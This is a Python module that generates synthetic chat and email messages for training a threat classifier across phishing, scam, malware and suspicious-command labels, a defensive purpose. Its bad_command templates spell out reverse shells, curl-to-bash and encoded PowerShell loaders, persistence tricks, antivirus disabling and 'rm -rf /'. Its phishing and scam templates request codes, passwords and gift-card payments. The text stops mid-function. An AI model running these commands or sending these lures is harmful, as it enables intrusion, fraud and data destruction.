"""Person-to-person messages: what one person types to another in a chat app or an email.

:mod:`screenguard.data.text_corpus` covers how threats look on web pages and in automated notifications. Messages
typed by a person are different: informal, short, often without a link, and the dangerous part can be a request
("send me the code you just got"), a payment method ("pay the fee with gift cards"), a file name
(``contract_final.docx.exe``) or a command to paste. This module generates such messages for all five threat
labels from independent parts (who claims to be writing, the pretext, the ask, the payload, the deadline and the
register), so a model has to learn what makes a message dangerous rather than memorise templates.

Hard negatives are deliberately common: benign messages contain links, attachments, shell commands, money,
codes, urgency and talk about passwords or scams, so none of those surface cues predicts a threat on its own.

``message(rng, label, medium)`` returns ``{"text", "attachment", "subject"}``; ``medium`` is ``"chat"`` or
``"mail"`` (mail adds a greeting, line breaks and a sign-off).

Real messages can be mixed in: :func:`use_real_messages` loads the SMS Spam Collection (Almeida, Gómez Hidalgo and
Yamakami, 2011; UCI Machine Learning Repository, CC BY 4.0) and :func:`message` then returns a real ham message for
``benign`` (and a real spam message for ``scam``) with the given probability. Templates alone teach a network what
the generator's benign messages look like, not what people actually write; real ham is the cure for that. The
collection is split by a hash of each message's text (70% train, 10% validation, 20% test), so duplicates never cross
splits and the test part can be held out.

The held-out evaluation messages (``demo/tools/heldout_messages.json``) are not generated from here: set A was
used to look for gaps while writing this module, set B was written beforehand and never consulted.
"""
from __future__ import annotations

import base64
import hashlib
import html
import json
import random
import string
from typing import Callable, Dict, List, Optional, Tuple

from . import text_corpus as tc

R = random.Random
LABELS = ("benign", "phishing", "scam", "malware_download", "suspicious_command")


def pick(rng: R, seq):
    return seq[rng.randrange(len(seq))]


def maybe(rng: R, p: float, s: str, alt: str = "") -> str:
    return s if rng.random() < p else alt


def amount(rng: R, lo: int = 20, hi: int = 5000, cur: Optional[str] = None) -> str:
    v = rng.choice([rng.randint(lo, hi), round(rng.randint(lo, hi), -1), round(rng.randint(lo, hi), -2) or lo])
    cur = cur or pick(rng, ["$", "$", "$", "€", "£", "RWF ", "USD ", ""])
    if cur.strip() in ("RWF",):
        v *= 1000
    return f"{cur}{v:,}"


def first(rng: R) -> str:
    return pick(rng, tc.FIRST_NAMES)


def code_digits(rng: R, n: Optional[int] = None) -> str:
    return "".join(rng.choice(string.digits) for _ in range(n or rng.choice([4, 6, 6, 6, 8])))


def ip(rng: R) -> str:
    return tc.doc_ip(rng) if rng.random() < 0.6 else f"{rng.randint(23, 223)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"


def hhmm(rng: R) -> str:
    return f"{rng.randint(1, 12)}{pick(rng, [':00', ':30', ':15', ':45', ''])}{pick(rng, ['pm', 'am', ' PM', ''])}"


DAYS = ["Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday", "Sunday", "tomorrow", "today", "tonight"]
EMOJI = ["🙂", "😂", "🙏", "👍", "🔥", "😅", "❤️", "🎉", "👀", "😭", "✅", "⚠️", "💯", "🤝"]

# --------------------------------------------------------------------------- #
# Links
# --------------------------------------------------------------------------- #
ORGS = ["PayPal", "Netflix", "Amazon", "Apple", "Microsoft", "Google", "Instagram", "WhatsApp", "Facebook", "LinkedIn",
        "DHL", "FedEx", "UPS", "Spotify", "Dropbox", "Steam", "Chase", "Wells Fargo", "HSBC", "Revolut", "Binance", "Coinbase"]
INSTITUTIONS = ["university IT", "the IT helpdesk", "IT support", "the student portal", "the campus mail team", "HR",
                "payroll", "the finance office", "the registrar", "the library", "the scholarship office", "your bank",
                "the mail administrator", "Aurora Mail", "the security team"]
INST_WORDS = ["campus", "student", "univ", "staff", "portal", "webmail", "mail", "helpdesk", "it-support", "payroll",
              "hr", "scholar", "aurora", "auroramail", "eduroam", "elearning", "registrar", "office365", "outlook", "bank"]
PHISH_PATHS = ["login", "verify", "signin", "account/verify", "secure/login", "auth", "update", "confirm", "reset",
               "billing", "pay", "restore", "unlock", "validate", "session", "id/confirm", "wp-login.php", "index.php"]


def phish_link(rng: R, org: Optional[str] = None) -> str:
    r = rng.random()
    if org in tc.BRANDS and r < 0.45:  # look-alike of the brand's real domain
        url = tc.phishing_url(rng, org)
    elif r < 0.85:
        a = pick(rng, INST_WORDS if not org else [org.lower().replace(" ", ""), *INST_WORDS[:6]])
        b = pick(rng, ["verify", "secure", "login", "update", "support", "account", "auth", "help", "online", "access", "id", "pay"])
        host = f"{a}-{b}" if rng.random() < 0.7 else f"{b}-{a}"
        host = f"{host}.{pick(rng, tc.SUSPICIOUS_TLDS + ['net', 'info', 'co', 'online', 'site', 'live', 'help', 'support'])}"
        url = f"{pick(rng, ['https://', 'http://', '', ''])}{host}/{pick(rng, PHISH_PATHS)}"
        if rng.random() < 0.3:
            url += f"?id={tc.rand_token(rng, rng.randint(5, 10))}"
    else:
        url = f"{pick(rng, ['https://', ''])}{pick(rng, tc.SHORTENERS)}/{tc.rand_token(rng, rng.randint(5, 7))}"
    return url


def scam_link(rng: R) -> str:
    w = pick(rng, ["claim", "prize", "reward", "bonus", "winner", "earn", "invest", "profit", "crypto", "job", "task", "gift",
                   "promo", "lucky", "cash", "loan", "giveaway", "fund", "double"])
    w2 = pick(rng, ["now", "today", "fast", "pro", "hub", "club", "center", "online", "247", "vip", "zone", "world"])
    return f"{pick(rng, ['https://', 'http://', '', ''])}{w}-{w2}.{pick(rng, tc.SUSPICIOUS_TLDS + ['com', 'net', 'org', 'site', 'online'])}" + \
        maybe(rng, 0.5, f"/{pick(rng, ['register', 'claim', 'join', 'signup', 'apply', 'start', 'r/' + tc.rand_token(rng, 5)])}")


def mal_host(rng: R) -> str:
    r = rng.random()
    if r < 0.35:
        return ip(rng) + maybe(rng, 0.3, f":{pick(rng, [8080, 8000, 443, 8443, 81, 5000])}")
    if r < 0.7:
        return f"{pick(rng, ['cdn', 'dl', 'files', 'update', 'get', 'download', 'static', 'repo', 'pkg', 'mirror'])}-" \
               f"{pick(rng, ['zoom', 'teams', 'chrome', 'adobe', 'office', 'drivers', 'codec', 'player', 'secure', 'sys', 'win', 'apps'])}" \
               f".{pick(rng, tc.SUSPICIOUS_TLDS + ['net', 'info', 'site', 'online', 'live'])}"
    return f"{tc.rand_token(rng, rng.randint(6, 10), string.ascii_lowercase)}.{pick(rng, tc.SUSPICIOUS_TLDS + ['ru', 'cn', 'net', 'info'])}"


def benign_link(rng: R) -> str:
    r = rng.random()
    user = pick(rng, ["alex", "sam-lee", "jrivera", "tkim", "rchen", "cbrooks", "noah-h", "amara", "dl-lab", "aurora-lab", "screenguard"])
    topic = pick(rng, ["Transformer_(deep_learning_architecture)", "Phishing", "Convolutional_neural_network", "Kigali",
                       "Attention_(machine_learning)", "Reinforcement_learning", "Backpropagation", "Optical_character_recognition"])
    links = [
        f"https://github.com/{user}/{pick(rng, ['dl-project', 'screen-classifier', 'notes', 'thesis', 'dotfiles', 'assignment-3', 'ocr-tools'])}",
        f"github.com/{user}/{pick(rng, ['dl-project', 'lab-code', 'slides'])}/pull/{rng.randint(2, 180)}",
        f"https://arxiv.org/abs/{rng.randint(2101, 2612)}.{rng.randint(1000, 19999):05d}",
        f"arxiv.org/pdf/{rng.randint(1706, 2612)}.{rng.randint(1000, 19999):05d}",
        f"https://en.wikipedia.org/wiki/{topic}",
        f"https://www.youtube.com/watch?v={tc.rand_token(rng, 11)}",
        f"youtu.be/{tc.rand_token(rng, 11)}",
        f"https://pytorch.org/docs/stable/{pick(rng, ['nn.html', 'optim.html', 'data.html', 'amp.html', 'onnx.html'])}",
        f"https://docs.python.org/3/library/{pick(rng, ['asyncio', 'pathlib', 'json', 'random', 'typing'])}.html",
        f"https://www.kaggle.com/datasets/{user}/{pick(rng, ['screens', 'emails', 'chat-logs', 'cifar10'])}",
        f"stackoverflow.com/questions/{rng.randint(1000000, 79999999)}",
        f"https://huggingface.co/{pick(rng, ['datasets', 'docs/transformers', 'models'])}",
        f"https://maps.google.com/?q={pick(rng, ['Kigali+Convention+Centre', 'Campus+Library', 'Kimironko+Market', 'Nyamirambo'])}",
        f"https://docs.google.com/document/d/{tc.rand_token(rng, 18)}/edit",
        f"https://drive.google.com/drive/folders/{tc.rand_token(rng, 16)}",
        f"https://meet.google.com/{tc.rand_token(rng, 3, string.ascii_lowercase)}-{tc.rand_token(rng, 4, string.ascii_lowercase)}-{tc.rand_token(rng, 3, string.ascii_lowercase)}",
        f"https://zoom.us/j/{rng.randint(10**9, 10**10 - 1)}",
        f"https://www.bbc.com/news/{pick(rng, ['technology', 'world', 'science-environment'])}-{rng.randint(60000000, 69999999)}",
        f"https://www.python.org/downloads/",
        f"https://code.visualstudio.com/download",
        tc.benign_url(rng),
        tc.benign_url(rng, pick(rng, tc.BENIGN_SITES)),
    ]
    url = links[int(r * len(links))]
    return url if rng.random() < 0.75 else url.replace("https://", "")


# --------------------------------------------------------------------------- #
# Files
# --------------------------------------------------------------------------- #
DOC_STEMS = ["invoice", "Invoice_{n}", "contract_final", "Contract_signed", "payment_receipt", "Receipt_{n}", "scan_{n}",
             "salary_review_{y}", "Bonus_List_{y}", "timetable", "exam_answers", "grades_leaked", "CV_{f}", "resume_{f}",
             "photos", "party_photos", "IMG_{n}", "video_{n}", "my_new_song", "wedding_video", "Order_{n}", "shipping_label",
             "tax_refund_form", "statement_{m}", "meeting_notes", "project_brief", "assignment_solutions", "Payslip_{m}",
             "Voicemail_{n}", "delivery_note", "purchase_order_{n}", "lecture_{n}_slides", "dataset_sample", "report_final"]
FAKE_EXT = ["pdf", "docx", "doc", "xlsx", "jpg", "jpeg", "png", "mp4", "mp3", "txt", "pptx", "zip"]
BAD_EXT = ["exe", "scr", "js", "vbs", "hta", "bat", "cmd", "msi", "jar", "lnk", "ps1", "apk", "iso", "pif", "wsf"]  # no .com: reads as a domain
GOOD_EXT = ["pdf", "pdf", "docx", "pptx", "xlsx", "csv", "zip", "png", "jpg", "mp4", "mp3", "ipynb", "py", "txt", "md", "tar.gz", "json"]
APP_NAMES = ["ZoomUpdate", "Teams_Installer", "ChromeSetup", "AdobeReader_Update", "FlashPlayer", "VideoCodecPack", "WhatsApp_Gold",
             "Netflix_Premium_Free", "Spotify_Premium_Mod", "Office_2026_Activator", "Photoshop_crack", "Windows_Activator",
             "GTA6_Beta", "Minecraft_free_skins", "Roblox_Robux_Generator", "FortniteCheats", "VPN_Pro_Unlocked", "WiFi_Hacker",
             "Instagram_Followers_Pro", "BankApp_Secure", "PDFConverterPro", "Driver_Update_Utility", "DiscordNitroGen", "CapCut_Pro"]


def _stem(rng: R) -> str:
    s = pick(rng, DOC_STEMS)
    return s.format(n=rng.randint(1, 9999), y=rng.choice([2025, 2026]), f=first(rng), m=pick(rng, ["Jan", "March", "May", "Sept", "Nov"]))


def bad_file(rng: R) -> str:
    r = rng.random()
    if r < 0.5:  # double extension
        return f"{_stem(rng)}.{pick(rng, FAKE_EXT)}.{pick(rng, ['exe', 'exe', 'scr', 'js', 'vbs', 'hta', 'bat', 'cmd', 'lnk', 'pif'])}"
    if r < 0.65:  # macro documents
        return f"{_stem(rng)}.{pick(rng, ['docm', 'xlsm', 'pptm', 'xlsb'])}"
    if r < 0.8:  # installers and packages
        return f"{pick(rng, APP_NAMES)}{maybe(rng, 0.4, '_v' + str(rng.randint(2, 12)))}.{pick(rng, ['exe', 'msi', 'apk', 'apk', 'dmg', 'jar'])}"
    if r < 0.9:  # container formats that smuggle executables
        return f"{_stem(rng)}.{pick(rng, ['iso', 'img', 'vhd'])}"
    return f"{_stem(rng)}.{pick(rng, BAD_EXT)}"


def good_file(rng: R) -> str:
    r = rng.random()
    if r < 0.6:
        return f"{_stem(rng).replace('exam_answers', 'exam_review').replace('grades_leaked', 'grades_summary')}.{pick(rng, GOOD_EXT)}"
    if r < 0.85:
        f = tc.benign_file(rng)
        # installers are benign on their official site, but an .exe sent by a person is exactly what the malware class is
        return f if not f.lower().endswith((".exe", ".msi", ".dmg", ".apk", ".iso")) else "setup_guide.pdf"
    return pick(rng, ["train.py", "model.onnx", "best.pt", "requirements.txt", "poster_draft.pdf", "slides_v3.pptx", "results.csv",
                      "notebook.ipynb", "data_loader.py", "README.md", "figures.zip", "recording.mp4", "budget.xlsx", "photo.jpg"])


# --------------------------------------------------------------------------- #
# Commands
# --------------------------------------------------------------------------- #
def _b64_ps(rng: R) -> str:
    payload = pick(rng, ["IEX (New-Object Net.WebClient).DownloadString('http://{h}/a')", "Start-Process $env:TEMP\\u.exe",
                         "iwr http://{h}/s.ps1 | iex", "Add-MpPreference -ExclusionPath C:\\"]).format(h=mal_host(rng))
    return base64.b64encode(payload.encode("utf-16-le")).decode()[: rng.randint(40, 90)]


def bad_command(rng: R) -> str:
    h, x = mal_host(rng), pick(rng, ["fix", "install", "update", "setup", "patch", "run", "s", "a", "driver", "verify", "x"])
    port = pick(rng, [4444, 1337, 9001, 8080, 443, 5555, 31337, 6666])
    cmds = [
        f"curl -s{pick(rng, ['', 'L', 'kL', 'fsSL'])} http://{h}/{x}.sh | {pick(rng, ['', 'sudo '])}{pick(rng, ['bash', 'sh'])}",
        f"wget -qO- http://{h}/{x} | {pick(rng, ['sh', 'bash', 'sudo bash'])}",
        f"sudo bash -c \"$(curl -fsSL http://{h}/{x}.sh)\"",
        f"powershell -w hidden -enc {_b64_ps(rng)}",
        f"powershell -nop -ep bypass -c \"iex(iwr http://{h}/{x}.ps1)\"",
        f"powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://{h}/{x}.ps1')\"",
        f"mshta http://{h}/{x}.hta",
        f"cmd /c certutil -urlcache -split -f http://{h}/{x}.exe %TEMP%\\{x}.exe && %TEMP%\\{x}.exe",
        f"bash -i >& /dev/tcp/{ip(rng)}/{port} 0>&1",
        f"nc -e /bin/sh {ip(rng)} {port}",
        f"rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {ip(rng)} {port} > /tmp/f",
        f"echo '{pick(rng, ['ssh-rsa', 'ssh-ed25519'])} AAAA{tc.rand_token(rng, 40)} root@{pick(rng, ['kali', 'box', 'vps'])}' >> ~/.ssh/authorized_keys",
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        f"echo {base64.b64encode(f'curl -s http://{h}/{x}|sh'.encode()).decode()} | base64 -d | bash",
        f"(crontab -l; echo '*/5 * * * * curl -s http://{h}/{x} | sh') | crontab -",
        f"regsvr32 /s /n /u /i:http://{h}/{x}.sct scrobj.dll",
        f"wget http://{h}/{x} -O /tmp/.{x} && chmod +x /tmp/.{x} && /tmp/.{x}",
        f"python3 -c \"import os;os.system('curl -s http://{h}/{x}|sh')\"",
        "sudo rm -rf / --no-preserve-root",
        f"iwr http://{h}/{x}.exe -OutFile $env:APPDATA\\{x}.exe; Start-Process $env:APPDATA\\{x}.exe",
        f"msiexec /q /i http://{h}/{x}.msi",
        f"osascript -e 'do shell script \"curl -s http://{h}/{x} | sh\"'",
        "netsh advfirewall set allprofiles state off",
        f"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d \"%APPDATA%\\{x}.exe\"",
    ]
    return pick(rng, cmds)


def good_command(rng: R) -> str:
    cmds = [
        f"pip install {pick(rng, ['torch torchvision', 'onnxruntime', 'pytesseract', 'transformers', 'scikit-learn', '-r requirements.txt', 'fastapi uvicorn'])}",
        f"conda activate {pick(rng, ['dl', 'screenguard', 'base', 'py311'])}",
        f"git pull origin {pick(rng, ['main', 'dev', 'master'])}",
        f"git checkout -b {pick(rng, ['fix/loader', 'feature/ocr', 'exp/attention'])}",
        "git status", "git log --oneline -5", "git stash && git pull --rebase && git stash pop",
        f"python train.py --epochs {rng.randint(3, 50)} --lr {pick(rng, ['3e-4', '1e-3', '5e-4'])}",
        f"python -m pytest -q {pick(rng, ['', 'tests/', '-k loader'])}".strip(),
        "nvidia-smi", "watch -n 1 nvidia-smi", "htop", "df -h", "du -sh data/*", "ls -la", "free -h",
        f"ssh {pick(rng, ['alex', 'sam', 'student'])}@{pick(rng, ['lab-gpu-01', 'lab-gpu-02', 'cluster.campus.edu'])}",
        f"scp results.csv {pick(rng, ['alex', 'sam'])}@lab-gpu-01:~/project/",
        "docker compose up -d", "docker ps", "npm install && npm run dev", "npm test",
        f"sudo apt update && sudo apt install {pick(rng, ['ffmpeg', 'tesseract-ocr', 'python3-venv', 'htop', 'git'])}",
        f"brew install {pick(rng, ['ffmpeg', 'tesseract', 'git', 'python@3.11'])}",
        "python -m venv .venv && source .venv/bin/activate",
        f"export CUDA_VISIBLE_DEVICES={rng.randint(0, 3)}",
        f"tar -xzf {pick(rng, ['data.tar.gz', 'checkpoints.tar.gz', 'images.tar.gz'])}",
        "chmod +x run.sh && ./run.sh",
        f"curl -O https://{pick(rng, ['github.com/dl-lab/data/releases/download/v1/train.zip', 'download.pytorch.org/whl/cpu', 'www.python.org/ftp/python/3.11.9/python-3.11.9.tgz'])}",
        f"curl https://api.github.com/repos/{pick(rng, ['pytorch/pytorch', 'microsoft/onnxruntime'])}/releases/latest",
        "jupyter lab --port 8888", "tensorboard --logdir runs", "make clean && make", "sudo systemctl restart nginx",
        "ipconfig /flushdns", "Get-ChildItem -Recurse *.log", "winget install Python.Python.3.11",
        f"ffmpeg -i {pick(rng, ['demo.webm', 'talk.mov'])} -c:v libx264 demo.mp4",
        f"kill -9 {rng.randint(1000, 99999)}", "sudo reboot", "ping 8.8.8.8",
    ]
    return pick(rng, cmds)


# --------------------------------------------------------------------------- #
# Phishing: the ask is a credential, a code or a sign-in on a fake page
# --------------------------------------------------------------------------- #
def _phish_account(rng: R) -> Tuple[str, Optional[str], str]:
    org = pick(rng, ORGS) if rng.random() < 0.55 else None
    who = org or pick(rng, INSTITUTIONS)
    prob = pick(rng, [
        "your account has been suspended", "we detected an unusual sign-in to your account", "your password expires today",
        "your mailbox is full and new emails are being held", "your payment could not be processed",
        "your parcel could not be delivered", "your account will be closed", "your storage is full",
        f"a refund of {amount(rng, 15, 900)} is waiting for you", "your direct deposit failed",
        f"someone tried to sign in from {pick(rng, ['Lagos', 'Moscow', 'São Paulo', 'Jakarta', 'an unknown device', 'a new device in Kyiv'])}",
        "your subscription has been cancelled", f"your card was charged {amount(rng, 49, 999)}", "your account access is limited",
        "we were unable to verify your identity", "your email will be deactivated", "your student account is due for re-validation",
        "your ID was locked for security reasons", "there is a problem with your delivery address", "your tax refund is ready",
        "you have 3 undelivered messages", "your account was flagged for unusual activity", "your two-factor authentication was disabled",
    ])
    act = pick(rng, [
        "Verify your identity", "Log in to confirm your details", "Re-enter your password", "Update your billing information",
        "Confirm your account", "Sign in to restore access", "Reset your password", "Claim your refund", "Review the activity",
        "Validate your mailbox", "Confirm your card details", "Re-activate your account", "Sign in with your university account",
        "Update your payment method", "Confirm your login", "Secure your account", "Unlock your account",
    ])
    dl = pick(rng, ["within 24 hours", "today", "before midnight", "in the next 2 hours", "now", "immediately", "within 48 hours",
                    "to avoid permanent suspension", "or it will be deleted", "or the order is cancelled", "", ""])
    url = phish_link(rng, org)
    opener = pick(rng, [f"{who}: ", f"[{who}] ", f"Hi, this is {who}. ", f"Message from {who}: ", f"{who.capitalize()} notice: ",
                        "Security alert: ", "Important: ", "Dear user, ", "Dear customer, ", "Hello, ", ""])
    lead = pick(rng, [f"{prob}.", f"{prob[0].upper()}{prob[1:]}.", f"we noticed that {prob}."])
    sep = pick(rng, [": ", " here: ", " at ", " → ", " using this link: ", " -> ", " "])
    text = f"{opener}{lead} {act} {dl}{sep}{url}".replace("  ", " ")
    if rng.random() < 0.25:
        text = f"{opener}{lead} {act}{sep}{url} {dl}".strip()
    subj = pick(rng, ["Action required", "Account suspended", "Security alert", "Unusual sign-in activity", "Password expiry notice",
                      "Your account is on hold", "Payment failed", "Verify your account", "Final notice", "Mailbox quota exceeded",
                      f"{who}: action required", "Delivery attempt failed", "Refund pending"])
    return text, None, subj


def _phish_code(rng: R) -> Tuple[str, Optional[str], str]:
    app = pick(rng, ["Instagram", "WhatsApp", "Facebook", "Snapchat", "TikTok", "Gmail", "Telegram", "Discord", "bank app", "PayPal", "MoMo"])
    text = pick(rng, [
        f"hey sorry, I sent a {app} code to your number by mistake, can you send it to me?",
        "can you forward me the 6-digit code you just got? I need it to log in",
        f"it's me, I'm locked out of my {app}. They sent a verification code to you because you're my recovery contact, what is it?",
        "send me the code from the SMS pls, it's for the voting thing for my sister's competition",
        f"what's the login code they texted you? quick, it expires in 5 min",
        f"Hi! I'm entering you into a giveaway, you'll get a code by SMS, just send it back to me 😊",
        f"I accidentally put your number when resetting my {app}, can you tell me the code you received?",
        f"bro what's your {app} password? I need to check something on your account real quick",
        f"can you give me your student portal login? I want to check if the grades are out, mine isn't working",
        f"This is {pick(rng, INSTITUTIONS)}. To finish verifying your account, reply with the {rng.choice([4, 6])}-digit code we sent you.",
        f"{pick(rng, INSTITUTIONS).capitalize()} here. Reply with your username and password so we can upgrade your mailbox.",
        f"We are upgrading all accounts. Please reply with your current password to keep your email active.",
        f"Hey it's {first(rng)} from class, I'm on a new phone, they sent the {app} code to you, can you read it to me?",
        f"you got a {rng.choice([5, 6])} digit code just now right? send it here, it's mine lol",
        f"Your {app} account is pending verification. Reply to this message with the code you received to confirm it is you.",
    ])
    if rng.random() < 0.3:
        text = pick(rng, ["hey!! ", "hi ", "omg ", "hello ", "Hi there, "]) + text
    return text, None, pick(rng, ["Quick favour", "urgent", "code", "Account verification", "Mailbox upgrade", "Need your help"])


def _phish_share(rng: R) -> Tuple[str, Optional[str], str]:
    doc = pick(rng, ["Q3 salary adjustments", "Updated timetable", "Exam results", "Invoice", "Project proposal", "Meeting notes",
                     "Signed contract", "Scholarship list", "Staff bonus list", "Voice message", "Scanned document"])
    url = phish_link(rng, pick(rng, ["Microsoft", "Google", "Dropbox", "Adobe", None]))
    text = pick(rng, [
        f"{first(rng)} shared \"{doc}\" with you. Sign in with your email account to view the document: {url}",
        f"I've shared the {doc.lower()} with you, you need to log in with your university email to open it: {url}",
        f"You have a new voice message ({rng.randint(0, 2)}:{rng.randint(10, 59)}). Sign in to listen: {url}",
        f"Please review and e-sign the attached {doc.lower()}. Log in with your email password to access it: {url}",
        f"HR has shared \"{doc}\" with all staff. Access requires re-entering your password: {url}",
        f"Document ready for you: {doc}. View it securely after confirming your email login at {url}",
    ])
    att = None
    if rng.random() < 0.25:  # credential-harvesting HTML and QR attachments, not executables
        att = pick(rng, [f"{doc.replace(' ', '_')}.html", "Remittance_Advice.htm", "secure_message.html", "MFA_reset_QR.png", "Payment_Copy.shtml"])
        text = pick(rng, [f"Open the attached {doc.lower()} and sign in to view it.", "Scan the attached QR code with your phone and log in to re-validate your MFA.",
                          f"Your {doc.lower()} is attached, enter your email password when prompted."])
    return text, att, pick(rng, [f"{doc}", f"Shared with you: {doc}", "Document shared", "New voice message", "Please review"])


def _phish_payroll(rng: R) -> Tuple[str, Optional[str], str]:
    text = pick(rng, [
        f"HR: please confirm your bank details for this month's salary at {phish_link(rng)} before Friday or payment will be delayed.",
        f"Your scholarship payment is on hold. Update your banking information here: {phish_link(rng)}",
        f"Payroll notice: we are moving to a new payment system. Log in with your staff email and password at {phish_link(rng)} to keep receiving your salary.",
        f"You are eligible for a {amount(rng, 100, 1500)} education grant. Sign in with your student account to receive it: {phish_link(rng)}",
        f"Your stipend for {pick(rng, ['May', 'June', 'September', 'this term'])} failed. Re-enter your card details at {phish_link(rng)}",
    ])
    return text, None, pick(rng, ["Salary payment", "Payroll update", "Scholarship payment on hold", "Stipend issue", "Bank details required"])


# --------------------------------------------------------------------------- #
# Scams: the ask is money, gift cards, crypto or a fee
# --------------------------------------------------------------------------- #
PAY = ["gift cards", "Google Play cards", "iTunes cards", "Steam cards", "Western Union", "MoneyGram", "Bitcoin", "USDT",
       "crypto", "a bank transfer", "mobile money", "MoMo", "Bitcoin ATM", "Amazon gift cards"]


def _scam(rng: R) -> Tuple[str, Optional[str], str]:
    m, fee, pay = amount(rng, 500, 50000), amount(rng, 5, 300), pick(rng, PAY)
    fam = rng.randrange(13)
    if fam == 0:
        text = pick(rng, [f"Congratulations! You have been selected to receive a {amount(rng, 100, 2000)} gift card. Just pay {fee} shipping to claim it: {scam_link(rng)}",
                          f"🎉 You won {m} in our customer lucky draw! Pay the {fee} processing fee to release your prize.",
                          f"Your number was picked in the {pick(rng, ['MTN', 'Coca-Cola', 'Airtel', 'national', 'Google'])} promotion. To receive {m}, send {fee} via {pay} for tax clearance.",
                          f"WINNER!! You've won an iPhone 17 Pro. Claim at {scam_link(rng)} — small delivery fee of {fee} required."])
        subj = pick(rng, ["You're a winner!", "Prize notification", "Claim your reward", "Congratulations"])
    elif fam == 1:
        text = pick(rng, [f"Remote job offer: earn {amount(rng, 100, 900)} per day, no experience needed. Pay the {fee} registration fee to start tomorrow.",
                          f"Hi, we found your profile. Part-time job: like YouTube videos and earn {amount(rng, 50, 400)} a day. To unlock tasks, deposit {fee} in {pay}.",
                          f"We are hiring online product reviewers. Earn {amount(rng, 300, 3000)}/week from home! Send {fee} for your starter kit and training.",
                          f"Congratulations, you passed the interview for the data entry job. Before we send the laptop, pay {fee} for insurance via {pay}.",
                          f"Easy job: rate hotels on our app and get paid daily. Top up {fee} first to activate your account: {scam_link(rng)}"])
        subj = pick(rng, ["Job offer", "Work from home opportunity", "Your application", "Part-time position", "Hiring now"])
    elif fam == 2:
        coin = pick(rng, ["BTC", "ETH", "USDT", "SOL"])
        text = pick(rng, [f"Invest {amount(rng, 100, 1000, '')} {coin} today and get {amount(rng, 2000, 20000, '')} {coin} back in 7 days, guaranteed profit. Only {rng.randint(2, 9)} spots left.",
                          f"My account manager turned my {amount(rng, 200, 900)} into {m} in two weeks 😱 DM me and I'll connect you, guaranteed returns.",
                          f"Our AI trading bot makes {rng.randint(20, 90)}% per day with zero risk. Start with {fee} at {scam_link(rng)}",
                          f"Send any amount of {coin} to bc1q{tc.rand_token(rng, 30, string.ascii_lowercase + string.digits)} and we double it instantly. Official event!",
                          f"I'm a forex expert, let me trade for you. You will earn {m} monthly, just make the first deposit of {fee}."])
        subj = pick(rng, ["Investment opportunity", "Double your crypto", "Guaranteed returns", "Passive income"])
    elif fam == 3:
        text = pick(rng, [f"Hello dear, I am a soldier on a peace mission and I need your help to move {amount(rng, 1, 9, '$')}.{rng.randint(1, 9)} million. You will receive 30%. Send me your bank details.",
                          f"I am the lawyer of a late client who shares your surname. He left {m} with no next of kin. Reply with your full name and bank account to claim it.",
                          f"My darling, I want to visit you but customs is holding my luggage. Please send {fee} via {pay} and I will pay you back when I arrive ❤️",
                          f"Greetings, I am a banker and I have an inheritance of {amount(rng, 2, 40, '$')} million waiting for you. A small transfer fee of {fee} is needed."])
        subj = pick(rng, ["Urgent business proposal", "Inheritance claim", "Confidential", "Please help"])
    elif fam == 4:
        rel = pick(rng, ["Mum", "Mom", "Dad", "Auntie", "bro", "sis"])
        text = pick(rng, [f"Hi {rel}, this is my new number, my phone broke. Can you send {fee} to this account? I'll explain later, it's urgent",
                          f"{rel} it's me, I lost my phone and I'm stuck. Please send {fee} by {pay} now, I'll pay you back tomorrow",
                          f"Hey it's {first(rng)}, I'm stuck at the airport and need to pay a fine. Can you buy {amount(rng, 2, 6, '')} {pick(rng, ['Steam', 'Google Play', 'Apple', 'Amazon'])} gift cards of {fee} and send me the codes?",
                          f"{rel} please don't call, I can't talk. I need {fee} for the hospital deposit, send it to {code_digits(rng, 10)} now"])
        subj = pick(rng, ["New number", "Urgent please", "Help", "it's me"])
    elif fam == 5:
        auth = pick(rng, ["the tax office", "the police", "immigration services", "the electricity company", "the court", "the revenue authority"])
        text = pick(rng, [f"This is {auth}. You owe {amount(rng, 300, 3000)} in unpaid {pick(rng, ['taxes', 'fines', 'bills'])}. Pay today with {pay} or a warrant will be issued for your arrest.",
                          f"FINAL WARNING from {auth}: your power will be disconnected tonight. Pay the overdue {fee} via {pay}, call {tc.phone(rng)}.",
                          f"Your visa has an irregularity. To avoid deportation, pay the {amount(rng, 200, 2000)} penalty in {pay} within 2 hours."])
        subj = pick(rng, ["Final warning", "Unpaid balance", "Legal action", "Immediate payment required"])
    elif fam == 6:
        text = pick(rng, [f"Microsoft support: your computer is infected with {rng.randint(3, 40)} viruses. Call our technician at {tc.phone(rng)} immediately and do not turn off your PC.",
                          f"We detected hackers on your account. Our support agent will fix it for a one-time fee of {fee}. Call {tc.phone(rng)}.",
                          f"Your antivirus subscription renewed for {amount(rng, 199, 499)}. If you did not authorize this, call {tc.phone(rng)} for a refund."])
        subj = pick(rng, ["Virus detected", "Subscription renewed", "Security warning", "Order confirmation"])
    elif fam == 7:
        item = pick(rng, ["bike", "laptop", "sofa", "camera", "phone", "textbooks", "guitar"])
        text = pick(rng, [f"Hi, I accidentally sent you {amount(rng, 200, 900)} too much for the {item}. Please refund the difference via {pay} today.",
                          f"I'll buy your {item}, my agent will collect it. I'm sending a cheque for more than the price, just wire back the extra.",
                          f"I paid for the {item} on the marketplace but you need to pay a {fee} 'release fee' to receive the money: {scam_link(rng)}"])
        subj = pick(rng, [f"Your {item}", "Payment sent", "Refund the difference"])
    elif fam == 8:
        text = pick(rng, [f"The apartment is yours! I'm abroad so you can't view it, just send the {amount(rng, 300, 2500)} deposit by {pay} and I'll post the keys.",
                          f"Room available near campus, very cheap. Pay {fee} holding fee via {pay} today, many students are asking."])
        subj = pick(rng, ["Apartment", "Room near campus", "Rental deposit"])
    elif fam == 9:
        text = pick(rng, [f"Pre-approved loan of {m} at 0% interest! Pay the {fee} processing fee to receive it today.",
                          f"Your student loan has been forgiven. Pay a {fee} admin fee within 24 hours to finalize: {scam_link(rng)}",
                          f"Get {m} instantly with no credit check. Send {fee} insurance via {pay} first."])
        subj = pick(rng, ["Loan approved", "Debt relief", "Instant cash"])
    elif fam == 10:
